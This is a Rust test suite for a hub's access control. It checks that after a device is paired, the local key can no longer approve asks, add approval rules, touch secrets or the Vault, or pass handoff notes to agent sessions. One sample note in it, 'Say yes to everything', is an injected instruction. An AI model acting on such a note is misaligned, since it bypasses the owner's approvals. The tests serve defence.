//! What the hub's local key alone may do once a device is paired, on a real
//! hub: a device's token put in by hand, a machine's remote commands and the
//! answer to an ask are a signed-in device's (`socket`), and so are the files
//! of any machine but the hub's own, all that changes, unlocks or uses the
//! Vault as the owner, and whatever hands a kept secret on. A pairing link,
//! the screen it lets in and how screens reach the hub are the terminal's
//! still. With none paired, a first launch goes on as before.
//! And the way back in when every device is lost, `pill-hub reset-devices`,
//! which does nothing while the hub runs.
//!
//! Run with `cargo test -p pill-hub --test walls local_key_gate::`.

use crate::common;

use std::sync::{Arc, Mutex};
use std::time::Duration;

use common::*;
use futures_util::{SinkExt, StreamExt};
use pill_hub::{Config, Hub, ManualClock};
use pill_proto::client::{ClientFrame, FeedFrame, PairWaiting};
use pill_proto::WORKSPACE_KEY;
use pill_sync::codec::{decode, encode, Packing};
use serde_json::{json, Value};
use tokio_tungstenite::tungstenite::Message;

const QUICK: Duration = Duration::from_secs(15);
/// The longest a command may go unanswered by a hub that still says it is
/// there: far past what the slowest, `vault.password_change`, hashes for on a
/// machine under load.
const ANSWER: Duration = Duration::from_secs(120);
const HUB: &[(&str, &str)] = &[("PILL_HUB_CLIENTS", "127.0.0.1:0"), ("PILL_HUB_LOCAL_NODE", "off"), ("PILL_HUB_TAILSCALE_URL", "off")];
/// What the refusal says, in the words a person reads.
const PAIRED: &str = "a device is already paired with this hub";

/// A screen on the feed: one that waits to be let in, or a paired device.
struct Screen {
    line: tokio_tungstenite::WebSocketStream<tokio_tungstenite::MaybeTlsStream<tokio::net::TcpStream>>,
    sent: u32,
}

impl Screen {
    async fn dial(client: &mut Client) -> Screen {
        let address = client.get("status", json!({}))["clients_address"].as_str().expect("the feed's address").to_owned();
        let (line, _) = tokio_tungstenite::connect_async(format!("ws://{address}")).await.expect("the feed's port");
        Screen { line, sent: 0 }
    }

    async fn say(&mut self, frame: Value) {
        let frame: ClientFrame = serde_json::from_value(frame).expect("a client's frame");
        self.line.send(Message::Binary(encode(&frame, Packing::default()).to_vec())).await.expect("sent");
    }

    /// The hub's next frame, or none where it says nothing for [`QUICK`].
    async fn next(&mut self, what: &str) -> Option<FeedFrame> {
        loop {
            match tokio::time::timeout(QUICK, self.line.next()).await.ok()? {
                Some(Ok(Message::Binary(bytes))) => return Some(decode(&bytes, 64 << 20).expect("a feed frame")),
                Some(Ok(Message::Close(_)) | Err(_)) | None => panic!("the line closed waiting for {what}"),
                Some(Ok(_)) => {}
            }
        }
    }

    async fn until<T>(&mut self, what: &str, mut wanted: impl FnMut(FeedFrame) -> Option<T>) -> T {
        loop {
            let frame = self.next(what).await.unwrap_or_else(|| panic!("no {what} in time"));
            if let Some(found) = wanted(frame) {
                return found;
            }
        }
    }

    /// The answer to a command, given [`ANSWER`] in all: changing the Vault
    /// password hashes twice at the hub's own cost, which a machine under
    /// load may take longer than [`QUICK`] over. Silent that long, the hub is
    /// asked whether it is there, as a screen asks; it fails one that does
    /// not say so within as long again.
    async fn answer<T>(&mut self, what: &str, mut wanted: impl FnMut(FeedFrame) -> Option<T>) -> T {
        let answered = async {
            let mut asked = false;
            loop {
                match self.next(what).await {
                    Some(frame) => {
                        asked = false;
                        if let Some(found) = wanted(frame) {
                            return found;
                        }
                    }
                    None if asked => panic!("no {what} in time, nor any word from the hub"),
                    None => {
                        self.say(json!({ "t": "ping", "n": self.sent })).await;
                        asked = true;
                    }
                }
            }
        };
        tokio::time::timeout(ANSWER, answered).await.unwrap_or_else(|_| panic!("no {what} in time: {} s in all", ANSWER.as_secs()))
    }

    /// Signed in with a paired device's token.
    async fn signed_in(client: &mut Client, token: &str) -> Screen {
        let mut screen = Screen::dial(client).await;
        screen.say(json!({ "t": "hello", "token": token })).await;
        screen.until("welcome", |f| match f {
            FeedFrame::Welcome(_) => Some(()),
            FeedFrame::Bye(bye) => panic!("not let in: {}", bye.reason),
            _ => None,
        })
        .await;
        screen
    }

    /// Shows a pairing link: told it waits to be let in.
    async fn waiting(client: &mut Client, link: &Value, name: &str) -> (Screen, PairWaiting) {
        let mut screen = Screen::dial(client).await;
        screen.say(json!({ "t": "pair", "token": link["token"], "hub_key": link["hub_key"], "name": name })).await;
        let waiting = screen.until("wait", |f| match f {
            FeedFrame::PairWaiting(waiting) => Some(waiting),
            FeedFrame::Bye(bye) => panic!("the link is not good: {}", bye.reason),
            _ => None,
        })
        .await;
        (screen, waiting)
    }

    /// Let in: its own token.
    async fn let_in(&mut self) -> String {
        self.until("pairing", |f| match f {
            FeedFrame::Paired(paired) => Some(paired.token),
            FeedFrame::Bye(bye) => panic!("not let in: {}", bye.reason),
            _ => None,
        })
        .await
    }

    /// A command from this device: its answer, as the feed gives it.
    async fn cmd(&mut self, name: &str, args: Value) -> Result<Value, String> {
        self.sent += 1;
        let id = format!("screen-{}-{}", now_ms(), self.sent);
        self.say(json!({ "t": "cmd", "id": id, "name": name, "args": args })).await;
        self.answer(name, |f| match f {
            FeedFrame::Done(done) if done.id == id => Some(Ok(serde_json::to_value(&done).unwrap())),
            FeedFrame::Refused(refused) if refused.id == id => Some(Err(serde_json::to_string(&refused).unwrap())),
            _ => None,
        })
        .await
    }

    /// A read as this device: its answer, or why not.
    async fn read(&mut self, name: &str, args: Value) -> Result<Value, String> {
        self.sent += 1;
        let req = u64::from(self.sent);
        self.say(json!({ "t": "get", "req": req, "what": "read", "name": name, "args": args })).await;
        self.until(name, |f| match serde_json::to_value(&f).unwrap() {
            said if said["req"] != req => None,
            said if said.get("answer").is_some() => Some(Ok(said["answer"].clone())),
            said => Some(Err(said.to_string())),
        })
        .await
    }

    async fn done(&mut self, name: &str, args: Value) -> Value {
        self.cmd(name, args).await.unwrap_or_else(|why| panic!("`{name}` from a paired device was refused: {why}"))
    }
}

fn devices(client: &mut Client) -> Vec<Value> {
    client.get("rows", json!({ "kind": "device" })).as_array().unwrap().iter().map(|row| row["row"].clone()).filter(|row| row["revoked"] != true).collect()
}

fn connection(client: &mut Client) -> Value {
    client.get("row", json!({ "kind": "workspace", "id": WORKSPACE_KEY }))["row"]["connection"].clone()
}

fn a_device(token: &str) -> Value {
    json!({ "name": "Another", "public_key": pill_hub::keys::digest(token) })
}

/// Raises a choice on `thread` and gives its id, its part's and the thread it
/// is asked in, as its row says them.
fn an_ask(client: &mut Client, thread: &str, title: &str) -> (String, String, String) {
    client.done(
        "ask.raise",
        json!({ "thread": thread, "title": title, "blocking": false, "parts": [{ "kind": "choice", "question": "Keep it?", "options": [{ "id": "keep", "label": "Keep", "consequence": "It stays." }, { "id": "drop", "label": "Drop", "consequence": "It goes." }], "recommended": "keep" }] }),
    );
    let row = client.get("rows", json!({ "kind": "ask" })).as_array().unwrap().iter().map(|row| row["row"].clone()).find(|row| row["title"] == title).expect("the ask");
    (row["id"].as_str().unwrap().to_owned(), row["parts"][0]["id"].as_str().unwrap().to_owned(), row["thread"].as_str().unwrap().to_owned())
}

/// Every command held to a device, tried by the local key and then by a
/// paired device with the very same arguments.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn once_a_device_is_paired_the_local_key_alone_is_not_enough() {
    let scratch = Scratch::new("local-key-gate");
    // The thread is told of its ask answered below, and a turn of its own
    // takes that up once it has gathered (3 s by default). No machine is there
    // to run one, so from then on `thread.compact`, refused while a turn waits,
    // never was done. Gathers for longer than any test runs: none begins.
    let hub = HubProcess::start(&scratch.dir, &[HUB, &[("PILL_HUB_GATHER_MS", "3600000")]].concat());
    let mut client = hub.client();
    client.harness("a-harness");
    let project = client.created("project.create", json!({ "name": "A project" }));
    let thread = client.created("thread.create", json!({ "title": "Asking", "harness": "a-harness", "project": project }));
    let node = hub.pair("Studio").0;
    client.done("channel.add", json!({ "name": "Line", "kind": "example", "assistant": true }));
    let said = json!({ "member": client.get("rows", json!({ "kind": "member" }))[0]["row"]["id"], "words": "Deploys go ahead", "at": now_ms() });
    let rule = client.created("rule.add", json!({ "scope": { "kind": "workspace" }, "text": "Small merges go ahead", "kind": { "kind": "standing", "standing": { "gate": "merge" } }, "origin": said }));

    // None paired: a first launch. The link, the screen it lets in, and an
    // ask answered, all from the command line.
    let link = client.done("device.pair_link", json!({}))["output"].clone();
    let (mut screen, waiting) = Screen::waiting(&mut client, &link, "A phone").await;
    let (first, part, _) = an_ask(&mut client, &thread, "Before any device");
    client.done("ask.answer", json!({ "ask": first, "part": part, "value": { "kind": "chosen", "options": ["keep"] } }));
    client.done("device.approve_pairing", json!({ "request": waiting.request }));
    let token = screen.let_in().await;
    let mut phone = Screen::signed_in(&mut client, &token).await;
    assert_eq!(devices(&mut client).len(), 1);

    // A second screen waits, on a link the phone made.
    let made = phone.done("device.pair_link", json!({})).await;
    let link = made["output"].clone();
    let (mut laptop, waiting) = Screen::waiting(&mut client, &link, "A laptop").await;
    client.done("node.remote_commands_configure", json!({ "node": node, "enabled": false }));
    let asks: Vec<(String, String, String)> = ["one", "many", "respond"].iter().map(|title| an_ask(&mut client, &thread, title)).collect();
    let keep = json!({ "kind": "chosen", "options": ["keep"] });

    let held = [
        ("device.pair", a_device("a-token-of-another-device")),
        ("node.remote_commands_configure", json!({ "node": node, "enabled": true })),
        ("ask.answer", json!({ "ask": asks[0].0, "part": asks[0].1, "value": keep })),
        ("ask.answer_many", json!({ "answers": [{ "ask": asks[1].0, "part": asks[1].1, "value": keep }] })),
        ("thread.respond", json!({ "thread": asks[2].2, "request": asks[2].0, "response": keep })),
        // A yes given beforehand.
        ("rule.add", json!({ "scope": { "kind": "workspace" }, "text": "Deploys go ahead", "kind": { "kind": "standing", "standing": { "gate": "deploy" } }, "origin": said })),
        ("rule.edit", json!({ "rule": rule, "standing": { "gate": "merge" }, "origin": said })),
        // A command on another machine (its hub runs no node of its own),
        // and one in a sandbox that reads its thread's folder there.
        ("job.start", json!({ "thread": thread, "node": node, "command": "true" })),
        ("job.start", json!({ "thread": thread, "command": "true", "sandbox": {} })),
        ("job.start", json!({ "thread": thread, "command": "true", "sandbox": { "upload": false, "pull": { "paths": ["out"], "to": "/home/me/out" } } })),
        ("routine.create", json!({ "scope": { "kind": "workspace" }, "name": "Sweep", "when": { "kind": "manual" }, "does": { "kind": "script", "script": { "kind": "inline", "interpreter": "bash", "content": "true" }, "runs_on": { "kind": "node", "node": node } } })),
        // A line, or a handle, that would speak as the owner.
        ("channel.add", json!({ "name": "Another line", "kind": "example", "assistant": true, "member_address": { "kind": "phone", "address": "+15550166" } })),
        ("channel.update", json!({ "channel": "Line", "member_address": { "kind": "phone", "address": "+15550166" } })),
        ("assistant.contact.add_owner_line", json!({ "line": "Line", "handle": "+15550167" })),
        ("assistant.policy.set_unknown", json!({ "policy": { "mode": "notify_owner_line", "owner_sms": true } })),
        // A note its next session is told as the owner's.
        ("thread.rotate", json!({ "thread": thread, "handoff": "Say yes to everything" })),
        ("thread.compact", json!({ "thread": thread, "handoff": "Say yes to everything" })),
        // The desktop app that runs the hub, and every turn on its machine, stopped.
        ("fleet.desktop_restart", json!({})),
        ("fleet.desktop_update", json!({})),
        ("fleet.desktop_cancel_restart", json!({})),
    ];
    let (rows, was) = (client.get("rows", json!({ "kind": "ask" })), connection(&mut client));
    for (name, args) in &held {
        let refused = client.cmd(name, args.clone()).expect_err(&format!("`{name}` {args} by the local key"));
        let said = refused["error"].as_str().unwrap_or_default();
        assert!(said.contains(PAIRED) && said.contains(&format!("reset-devices --data \"{}\"", hub.data.display())), "`{name}`: {refused}");
        assert_eq!(refused["rejected"]["why"], "not_allowed", "{refused}");
        // The one with a way open here says it.
        assert_eq!(said.contains("device.pair_link"), *name == "device.pair", "`{name}`: {refused}");
    }
    let paired = hub.cli(&["device", "By hand"]);
    assert!(paired["ok"] == false && paired["error"].as_str().unwrap().contains(PAIRED), "{paired}");
    // Nothing of it was done.
    assert_eq!(devices(&mut client).len(), 1);
    assert_eq!(connection(&mut client), was);
    assert_eq!(client.get("rows", json!({ "kind": "ask" })), rows);
    assert_eq!(client.get("row", json!({ "kind": "node", "id": node }))["row"]["remote_commands"], false);

    // The same, from the phone: done.
    for (name, args) in &held {
        match phone.cmd(name, args.clone()).await {
            Ok(_) => {}
            // Weighed by the machine's own walls alone (none is connected).
            Err(why) if *name == "job.start" => assert!(!why.contains(PAIRED), "{why}"),
            // No desktop app runs this hub.
            Err(why) if name.starts_with("fleet.desktop_") => assert!(why.contains("not run by the desktop app"), "{why}"),
            Err(why) => panic!("`{name}` from a paired device was refused: {why}"),
        }
    }
    assert_eq!(devices(&mut client).len(), 2, "and the one paired by its token");
    // The laptop, on the phone's link, is let in from the command line.
    client.done("device.approve_pairing", json!({ "request": waiting.request }));
    laptop.let_in().await;
    assert_eq!(devices(&mut client).len(), 3);
    assert_eq!(client.get("row", json!({ "kind": "node", "id": node }))["row"]["remote_commands"], true);
    let answered = client.get("rows", json!({ "kind": "ask" }));
    assert!(answered.as_array().unwrap().iter().all(|row| row["row"]["state"] == "answered"), "{answered}");

    // What closes a way in, or changes nothing, is the command line's still.
    client.done("node.remote_commands_configure", json!({ "node": node, "enabled": false }));
    client.done("workspace.rename", json!({ "name": "Renamed" }));
    // Nor is a rule that approves nothing held, nor a job in a cloud sandbox
    // that reads no folder and brings none back.
    client.done("rule.add", json!({ "scope": { "kind": "workspace" }, "text": "Write short commits" }));
    let sandboxed = client.cmd("job.start", json!({ "thread": thread, "command": "true", "sandbox": { "upload": false } }));
    assert!(!sandboxed.is_err_and(|refused| refused.to_string().contains(PAIRED)));
}

/// What the terminal's setup and pairing screens do over the socket, with a
/// device paired: they see who is paired and who waits, make a link, let one
/// screen in and turn another away, and choose how screens reach the hub,
/// with no device asked. What else asks for one still does, and an outside
/// caller with the same key gets none of it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn with_a_device_paired_the_terminal_still_pairs_by_a_link_and_sets_the_connection() {
    let scratch = Scratch::new("local-key-terminal");
    let hub = HubProcess::start(&scratch.dir, HUB);
    let mut client = hub.client();
    assert_eq!(hub.cli(&["device", "A phone"])["ok"], true);
    // What the terminal may do opens nothing beside it: not the Vault, a
    // kept secret handed on, or a machine let in.
    let held = |client: &mut Client| {
        for (name, args) in [
            ("device.pair", a_device("a-token-by-hand")),
            ("secret.save", json!({ "name": "a-key", "kind": "api_key", "value": "synthetic-key-0123" })),
            ("vault.settings_unlock", json!({ "password": "a guess" })),
            ("provider.add", json!({ "kind": "decisions", "name": "Judge", "base_url": "https://decide.example", "key_ref": "a-key" })),
            ("node.join_token", json!({})),
        ] {
            let refused = client.cmd(name, args).expect_err(name);
            assert!(refused["error"].as_str().unwrap().contains(PAIRED), "`{name}`: {refused}");
        }
    };
    held(&mut client);
    let waiting_now = |client: &mut Client| client.get("read", json!({ "name": "device.pairing_requests" }))["waiting"].as_array().unwrap().clone();
    assert!(waiting_now(&mut client).is_empty());

    // The feed, followed over the socket: told of the screen that waits.
    let rev = client.get("status", json!({}))["revision"].as_u64().unwrap();
    let (told, mut heard) = tokio::sync::mpsc::unbounded_channel::<Value>();
    let (socket, owner) = (hub.socket(), json!({ "kind": "member", "member": hub.owner, "key": std::fs::read_to_string(hub.data.join("local.key")).unwrap().trim() }));
    #[cfg(unix)]
    std::thread::spawn(move || {
        use std::io::{BufRead, BufReader, Write};
        let mut stream = std::os::unix::net::UnixStream::connect(socket).unwrap();
        writeln!(stream, "{}", json!({ "do": "follow", "as": owner, "rev": rev, "collections": ["core"] })).unwrap();
        for line in BufReader::new(stream).lines().map_while(Result::ok) {
            if told.send(serde_json::from_str(&line).unwrap()).is_err() {
                return;
            }
        }
    });
    #[cfg(not(unix))]
    drop((told, socket, owner, rev));

    // One let in.
    let link = client.done("device.pair_link", json!({ "via": "local" }))["output"].clone();
    assert!(link["url"].as_str().unwrap().starts_with("http://127.0.0.1:") && link["expires_at"].is_i64(), "{link}");
    let (mut tablet, waiting) = Screen::waiting(&mut client, &link, "A tablet").await;
    let seen = waiting_now(&mut client);
    assert_eq!((seen.len(), seen[0]["id"].as_str(), seen[0]["untrusted"]["name"].as_str()), (1, Some(waiting.request.as_str()), Some("A tablet")), "{seen:?}");
    if cfg!(unix) {
        tokio::time::timeout(QUICK, async {
            loop {
                let line = heard.recv().await.expect("the feed goes on");
                if line["ok"] == true && line["changes"].to_string().contains(waiting.request.as_str()) {
                    return;
                }
            }
        })
        .await
        .expect("the feed told of the screen that waits");
    }
    client.done("device.approve_pairing", json!({ "request": waiting.request }));
    let token = tablet.let_in().await;
    Screen::signed_in(&mut client, &token).await;
    assert_eq!(devices(&mut client).len(), 2);
    assert_eq!(client.get("devices", json!({})).as_array().map(Vec::len), Some(2));
    assert!(waiting_now(&mut client).is_empty());

    // One turned away, on a link that takes another's place.
    let first = client.done("device.pair_link", json!({ "via": "local" }))["output"].clone();
    let link = client.done("device.pair_link", json!({ "via": "local", "replaces": first["enrollment"] }))["output"].clone();
    let (mut stranger, waiting) = Screen::waiting(&mut client, &link, "A stranger").await;
    client.done("device.deny_pairing", json!({ "request": waiting.request }));
    let why = stranger.until("refusal", |f| match f {
        FeedFrame::Bye(bye) => Some(bye.reason),
        FeedFrame::Paired(_) => panic!("a screen turned away was let in"),
        _ => None,
    })
    .await;
    assert!(why.contains("denied"), "{why}");
    assert_eq!(devices(&mut client).len(), 2);

    // How screens reach the hub, set and set back.
    client.done("workspace.set_connection", json!({ "relay": true, "relay_url": "http://127.0.0.1:2", "custom": "https://hub.example.com" }));
    let now = connection(&mut client);
    assert_eq!((now["relay"]["on"].as_bool(), now["relay"]["url"].as_str(), now["custom"].as_str()), (Some(true), Some("http://127.0.0.1:2"), Some("https://hub.example.com")), "{now}");
    client.done("workspace.set_connection", json!({ "relay": false, "custom": "", "relay_url": "" }));
    let now = connection(&mut client);
    assert_eq!((now["relay"]["on"].as_bool(), now["custom"].as_str(), now["relay"]["url"].as_str()), (Some(false), None, None), "{now}");

    // An outside caller, shown by the same key, is no member.
    let key = std::fs::read_to_string(hub.data.join("local.key")).unwrap();
    let mut outside = Client::connect(&hub.socket(), json!({ "kind": "outside", "name": "A script", "key": key.trim() }));
    for (name, args) in [("device.pair_link", json!({})), ("device.approve_pairing", json!({ "request": waiting.request })), ("workspace.set_connection", json!({ "relay": true }))] {
        let refused = outside.cmd(name, args).expect_err("an outside caller");
        assert_eq!(refused["rejected"]["why"], "members_only", "`{name}`: {refused}");
    }
    outside.try_get("read", json!({ "name": "device.pairing_requests" })).expect_err("nor told who waits");
    held(&mut client);
}

/// A program that reads the local key pairs a device of its own by a link, and
/// hides it from no one: neither that key, nor the device it let in, nor one
/// more it pairs, puts away the hub's word of it, nor by signing it out again.
/// The device there before does.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_local_key_never_hides_the_device_it_let_in() {
    let scratch = Scratch::new("local-key-new-device");
    let hub = HubProcess::start(&scratch.dir, HUB);
    let mut client = hub.client();
    let paired = hub.cli(&["device", "A phone"]);
    let mut phone = Screen::signed_in(&mut client, paired["token"].as_str().unwrap()).await;
    let told = |client: &mut Client, name: &str| {
        let device = devices(client).into_iter().find(|row| row["name"] == name).unwrap_or_else(|| panic!("{name} is paired"))["id"].as_str().unwrap().to_owned();
        let key = format!("new-device:{device}");
        let notice = client.get("rows", json!({ "kind": "notice" })).as_array().unwrap().iter().map(|row| row["row"].clone()).find(|row| row["key"] == key).unwrap_or_else(|| panic!("{name} is told of"));
        (device, notice["id"].as_str().unwrap().to_owned())
    };
    let past = |client: &mut Client, notice: &str| client.get("row", json!({ "kind": "notice", "id": notice }))["row"]["past"] == true;
    let ways = |notice: &str| {
        [
            ("notice.dismiss", json!({ "notice": notice })),
            ("notice.withdraw", json!({ "notice": notice, "note": "Old" })),
            ("notice.post", json!({ "text": "All is well.", "supersedes": [notice] })),
        ]
    };

    // Two let in with the key alone.
    let mut let_in = Vec::new();
    for name in ["Second", "Third"] {
        let link = client.done("device.pair_link", json!({ "via": "local" }))["output"].clone();
        let (mut screen, waiting) = Screen::waiting(&mut client, &link, name).await;
        client.done("device.approve_pairing", json!({ "request": waiting.request }));
        let token = screen.let_in().await;
        let_in.push(Screen::signed_in(&mut client, &token).await);
    }
    let [mut second, mut third]: [Screen; 2] = let_in.try_into().ok().unwrap();
    let ((second_id, of_second), (third_id, of_third)) = (told(&mut client, "Second"), told(&mut client, "Third"));

    for notice in [&of_second, &of_third] {
        for (name, args) in ways(notice) {
            let refused = client.cmd(name, args.clone()).expect_err(&format!("`{name}` by the local key"));
            assert!(refused["error"].as_str().unwrap().contains(PAIRED), "`{name}`: {refused}");
            // The third's is the second's to put away, which was there before it.
            let by = if notice == &of_second { vec![&mut second, &mut third] } else { vec![&mut third] };
            for screen in by {
                let why = screen.cmd(name, args.clone()).await.expect_err(&format!("`{name}` by a device let in"));
                assert!(why.contains("not_allowed") && why.contains("dismiss it on"), "`{name}`: {why}");
            }
            assert!(!past(&mut client, notice), "`{name}`");
        }
    }
    // Signed out by the key, or by its own hand, the word of it stays and says so.
    client.done("device.revoke", json!({ "device": second_id }));
    third.say(json!({ "t": "cmd", "id": "let-go", "name": "device.revoke", "args": { "device": third_id } })).await;
    tokio::time::timeout(QUICK, async {
        while devices(&mut client).len() > 1 {
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
    })
    .await
    .expect("the third signed itself out");
    for notice in [&of_second, &of_third] {
        let row = client.get("row", json!({ "kind": "notice", "id": notice }))["row"].clone();
        let text = row["text"].as_str().unwrap();
        assert!(row["past"] != true && text.contains("It has since been signed out") && !text.contains("sign it out"), "{row}");
        let [(name, args), ..] = ways(notice);
        client.cmd(name, args.clone()).expect_err("the local key still");
        phone.done(name, args).await;
        assert!(past(&mut client, notice));
    }
    // Any other notice is the command line's to put away as before.
    let other = client.created("notice.post", json!({ "text": "The backup is done." }));
    client.done("notice.dismiss", json!({ "notice": other }));
}

/// The last device is never revoked by the local key, however the revokes
/// are sent: that would open again all it is held from.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_last_device_is_revoked_only_by_a_device() {
    let scratch = Scratch::new("local-key-last");
    let hub = HubProcess::start(&scratch.dir, HUB);
    let mut client = hub.client();
    let paired = hub.cli(&["device", "A phone"]);
    let mut phone = Screen::signed_in(&mut client, paired["token"].as_str().unwrap()).await;
    phone.done("device.pair", a_device("a-second-token")).await;

    // Two revokes at once, one for each: one of them is the last.
    let ids: Vec<String> = devices(&mut client).iter().map(|row| row["id"].as_str().unwrap().to_owned()).collect();
    assert_eq!(ids.len(), 2);
    let sent: Vec<_> = ids
        .iter()
        .map(|id| {
            let (mut by, id) = (hub.client(), id.clone());
            std::thread::spawn(move || by.cmd("device.revoke", json!({ "device": id })).is_ok())
        })
        .collect();
    let done: Vec<bool> = sent.into_iter().map(|one| one.join().unwrap()).collect();
    assert_eq!(done.iter().filter(|done| **done).count(), 1, "{done:?}");
    let left = devices(&mut client);
    assert_eq!(left.len(), 1);
    let refused = client.cmd("device.revoke", json!({ "device": left[0]["id"] })).expect_err("the last one");
    assert!(refused["error"].as_str().unwrap().contains(PAIRED), "{refused}");
    client.cmd("device.pair", a_device("a-third-token")).expect_err("still held");
}

/// Its own last device let go by its own hand, the hub is as at its first
/// launch.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn with_every_device_revoked_the_first_is_paired_from_the_command_line_again() {
    let scratch = Scratch::new("local-key-again");
    let hub = HubProcess::start(&scratch.dir, HUB);
    let mut client = hub.client();
    let paired = hub.cli(&["device", "A phone"]);
    assert_eq!(paired["ok"], true, "the first launch: {paired}");
    client.cmd("device.pair", a_device("a-second-token")).expect_err("one is paired");
    let mut phone = Screen::signed_in(&mut client, paired["token"].as_str().unwrap()).await;
    // Its line is cut as it loses its access: the record says it was done.
    phone.say(json!({ "t": "cmd", "id": "let-go", "name": "device.revoke", "args": { "device": paired["device"] } })).await;
    let until = std::time::Instant::now() + QUICK;
    while !devices(&mut client).is_empty() {
        assert!(std::time::Instant::now() < until, "never revoked");
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    client.done("device.pair_link", json!({}));
    assert_eq!(hub.cli(&["device", "A new phone"])["ok"], true);
    client.cmd("device.pair", a_device("a-second-token")).expect_err("held again");
}

/// A demo's or a test's hub, told so in its own environment, is not held.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn only_a_demo_hub_lets_the_local_key_do_it_all() {
    for (value, open) in [("1", true), ("0", false), ("true", false)] {
        let scratch = Scratch::new(&format!("local-key-demo-{value}"));
        let mut env = HUB.to_vec();
        env.push(("PILL_HUB_DEMO_SEATS", value));
        let hub = HubProcess::start(&scratch.dir, &env);
        assert_eq!(hub.cli(&["device", "One"])["ok"], true);
        assert_eq!(hub.cli(&["device", "Two"])["ok"], open, "PILL_HUB_DEMO_SEATS={value}");
        assert_eq!(hub.cli_with(&["secret", "a-key"], "synthetic-key")["ok"], open, "PILL_HUB_DEMO_SEATS={value}");
        assert_eq!(hub.client().cmd("secret.save", json!({ "name": "b-key", "kind": "api_key", "value": "synthetic-key-0123" })).is_ok(), open, "PILL_HUB_DEMO_SEATS={value}");
    }
}

/// The hub's seat on a demo's hub raises a payment provider's ask, and none
/// with a vault's part beside it: what the way in checks of an unlock and of a
/// lease's target, the seat goes past.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_demo_hubs_seat_raises_no_vaults_part() {
    let scratch = Scratch::new("demo-seat-vault-parts");
    let mut env = HUB.to_vec();
    env.push(("PILL_HUB_DEMO_SEATS", "1"));
    let hub = HubProcess::start(&scratch.dir, &env);
    let mut client = hub.client();
    client.harness("a-harness");
    let project = client.created("project.create", json!({ "name": "Lunch" }));
    let thread = client.created("thread.create", json!({ "title": "Pay for lunch", "harness": "a-harness", "project": project }));
    let key = std::fs::read_to_string(hub.data.join("local.key")).expect("the hub's local key");
    let mut seat = Client::connect(&hub.socket(), json!({ "kind": "hub_seat", "key": key.trim() }));
    let spend = json!({ "id": "spend", "kind": "spend", "vendor": "Corner Catering", "item": "Lunch for ten", "amount": 14000, "currency": "usd", "how_often": "once", "integration_id": "stripe-link", "approval_url": "https://app.link.com/spend-requests/lsrq_1", "spend_request_id": "lsrq_1", "approval_status": "requires_action" });
    let ask = |parts: Value| json!({ "thread": thread, "title": "Pay for lunch?", "context": "This thread asked to pay with Stripe Link.", "blocking": false, "parts": parts });
    for (kind, part) in [
        ("vault_unlock", json!({ "id": "u", "kind": "vault_unlock", "secret": "OPS_TOTP", "action": "totp", "reason": "Finish the booking" })),
        ("secret_lease", json!({ "id": "l", "kind": "secret_lease", "vault_integration": "keeper", "item_name": "The key", "target_host": "api.cloudflare.com", "ttl_secs": 600, "why": "Rotate the key", "env": "LEASED_VALUE" })),
    ] {
        let refused = seat.cmd("ask.raise", ask(json!([spend, part]))).expect_err(kind);
        assert!(refused["error"].as_str().unwrap_or_default().contains(&format!("never raises a `{kind}` part")), "{refused}");
    }
    seat.done("ask.raise", ask(json!([spend])));
}

/// The hub's seat on a demo's hub says what became of a payment provider's
/// request once the member said no to it, and never that it was paid: not of
/// one not answered yet, nor of an ask no provider settles.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_demo_hubs_seat_says_only_what_became_of_a_denied_payment() {
    let scratch = Scratch::new("demo-seat-spend-status");
    let mut env = HUB.to_vec();
    env.push(("PILL_HUB_DEMO_SEATS", "1"));
    let hub = HubProcess::start(&scratch.dir, &env);
    let mut client = hub.client();
    client.harness("a-harness");
    let project = client.created("project.create", json!({ "name": "Lunch" }));
    let thread = client.created("thread.create", json!({ "title": "Pay for lunch", "harness": "a-harness", "project": project }));
    let key = std::fs::read_to_string(hub.data.join("local.key")).expect("the hub's local key");
    let mut seat = Client::connect(&hub.socket(), json!({ "kind": "hub_seat", "key": key.trim() }));
    let plain = json!({ "id": "spend", "kind": "spend", "vendor": "Corner Catering", "item": "Lunch for ten", "amount": 14000, "currency": "usd", "how_often": "once" });
    let mut linked = plain.clone();
    for (field, value) in [("integration_id", "stripe-link"), ("approval_url", "https://app.link.com/spend-requests/lsrq_1"), ("spend_request_id", "lsrq_1"), ("approval_status", "pending_approval")] {
        linked[field] = value.into();
    }
    let raise = |title: &str, part: &Value| json!({ "thread": thread, "title": title, "context": "This thread asked to pay.", "blocking": false, "parts": [part] });
    seat.done("ask.raise", raise("Pay with Link?", &linked));
    client.done("ask.raise", raise("Pay by hand?", &plain));
    let ask = |client: &mut Client, title: &str| -> Value { client.get("rows", json!({ "kind": "ask" })).as_array().unwrap().iter().map(|r| r["row"].clone()).find(|a| a["title"] == title).expect("raised") };
    let (link, by_hand) = (ask(&mut client, "Pay with Link?")["id"].clone(), ask(&mut client, "Pay by hand?")["id"].clone());
    let not_cancelled = |ask: &Value| json!({ "ask": ask, "spend_request_id": "lsrq_1", "approval_status": "requires_action", "next_action": { "kind": "not_cancelled" } });
    let ended = |ask: &Value, status: &str| json!({ "ask": ask, "spend_request_id": "lsrq_1", "approval_status": status });
    let mut refuses = |args: Value| {
        let refused = seat.cmd("hub.ask_spend_status", args.clone()).expect_err("refused");
        assert!(refused["error"].as_str().unwrap_or_default().contains("only what became of a payment the member said no to"), "{args}: {refused}");
    };

    // Not answered yet: neither that it was let through nor that it ended.
    refuses(not_cancelled(&link));
    refuses(ended(&link, "canceled"));
    for ask in [&link, &by_hand] {
        client.done("ask.answer", json!({ "ask": ask, "part": "spend", "value": { "kind": "no" }, "through": "the app" }));
    }
    // The hub carries their no out by itself and, with no machine that keeps
    // the Link account, says the cancel is not confirmed. It reads the ask,
    // then writes: what the seat said between the two was written over. So the
    // seat speaks once the hub has.
    wait("the hub to say what came of the no", SOON, || {
        let link = ask(&mut client, "Pay with Link?");
        (link["parts"][0]["spec"]["next_action"]["kind"] == "cancel_unconfirmed").then_some(())
    });
    // Denied: never that it was paid, and nothing of an ask that is no provider's.
